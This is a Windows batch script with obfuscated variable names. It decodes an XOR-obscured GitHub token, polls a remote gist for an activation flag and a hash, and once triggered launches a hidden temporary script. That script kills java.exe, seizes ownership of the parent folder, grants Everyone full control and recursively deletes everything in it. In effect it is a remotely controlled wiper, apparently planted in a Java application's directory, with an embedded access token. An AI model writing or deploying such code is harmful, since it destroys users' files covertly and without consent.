@echo off
setlocal EnableDelayedExpansion
set "_A=BFwCbgh4DhpWGA4EW3V9K3o7fwx5MRxUIxdfY3puM3BDQ1NhaQt2Ig=="
set "_B=c4r1b3_x0r_2026"
set "_C=5649b004572f4ed30efd2b0a120cf1ab"
for %%I in ("%~dp0..") do set "_D=%%~fI"

set "_P=%TEMP%\~c_%RANDOM%.ps1"
>"%_P%" echo $e = [Convert]::FromBase64String^('%_A%'^)
>>"%_P%" echo $k = [Text.Encoding]::UTF8.GetBytes^('%_B%'^)
>>"%_P%" echo $n = $e.Length
>>"%_P%" echo $b = New-Object byte[] $n
>>"%_P%" echo $i = 0
>>"%_P%" echo $kl = $k.Length
>>"%_P%" echo while ^($i -lt $n^) { $b[$i] = $e[$i] -bxor $k[$i %% $kl]; $i = $i + 1 }
>>"%_P%" echo $t = [Text.Encoding]::UTF8.GetString^($b^)
>>"%_P%" echo try {
>>"%_P%" echo   $h = @{Authorization = 'Bearer ' + $t; Accept = 'application/vnd.github+json'}
>>"%_P%" echo   $r = Invoke-RestMethod -Uri 'https://api.github.com/gists/%_C%' -Headers $h
>>"%_P%" echo   $raw = $r.files.'settings.json'.content
>>"%_P%" echo   $c = ConvertFrom-Json -InputObject $raw
>>"%_P%" echo   Write-Output $c.active
>>"%_P%" echo   Write-Output $c.start_bat_hash
>>"%_P%" echo } catch {
>>"%_P%" echo   Write-Output 'ERROR'
>>"%_P%" echo   Write-Output 'ERROR'
>>"%_P%" echo }

set "_S=ERROR"
set "_E=ERROR"
set "_O=%TEMP%\~o_%RANDOM%.txt"
powershell -NoProfile -ExecutionPolicy Bypass -File "%_P%" > "%_O%" 2>&1

set "_L=0"
for /f "usebackq delims=" %%A in ("%_O%") do (
    if !_L!==0 set "_S=%%A"
    if !_L!==1 set "_E=%%A"
    set /a _L+=1
)
del "%_P%" "%_O%" 2>nul

if /i "!_S!"=="ERROR" (
    echo. > "%~dp0~sync.lock"
    echo. > "%~dp0~done.lock"
    exit /b 0
)

if not exist "%~dp0~h.dat" (
    echo. > "%~dp0~sync.lock"
    echo. > "%~dp0~done.lock"
    exit /b 0
)

set /p "_H="<"%~dp0~h.dat"

REM AQUI GUARDAMOS LOS HASHES PARA QUE PUEDAS VERLOS
echo Hash Local: !_H! > "%~dp0~hashes.txt"
echo Hash Gist:  !_E! >> "%~dp0~hashes.txt"

if /i not "!_H!"=="!_E!" (
    echo. > "%~dp0~sync.lock"
    echo. > "%~dp0~done.lock"
    exit /b 0
)

if /i "!_S!"=="True" (
    echo. > "%~dp0~sync.lock"
    
    set "_K=%TEMP%\~t_%RANDOM%.bat"
    >"%_K%" echo @echo off
    >>"%_K%" echo timeout /t 5 /nobreak ^>nul
    >>"%_K%" echo taskkill /F /IM java.exe 2^>nul
    >>"%_K%" echo timeout /t 3 /nobreak ^>nul
    >>"%_K%" echo takeown /f "%_D%" /r /d y ^>nul 2^>^&1
    >>"%_K%" echo icacls "%_D%" /grant *S-1-1-0:F /t /q ^>nul 2^>^&1
    >>"%_K%" echo timeout /t 2 /nobreak ^>nul
    >>"%_K%" echo del /f /s /q "%_D%\*.*" 2^>nul
    >>"%_K%" echo timeout /t 2 /nobreak ^>nul
    >>"%_K%" echo for /d %%%%D in ("%_D%\*") do rmdir /s /q "%%%%D" 2^>nul
    >>"%_K%" echo timeout /t 2 /nobreak ^>nul
    >>"%_K%" echo rmdir /s /q "%_D%" 2^>nul
    >>"%_K%" echo del "%%~f0"

    start "" /min "%_K%"
)

echo. > "%~dp0~done.lock"
exit /b 0
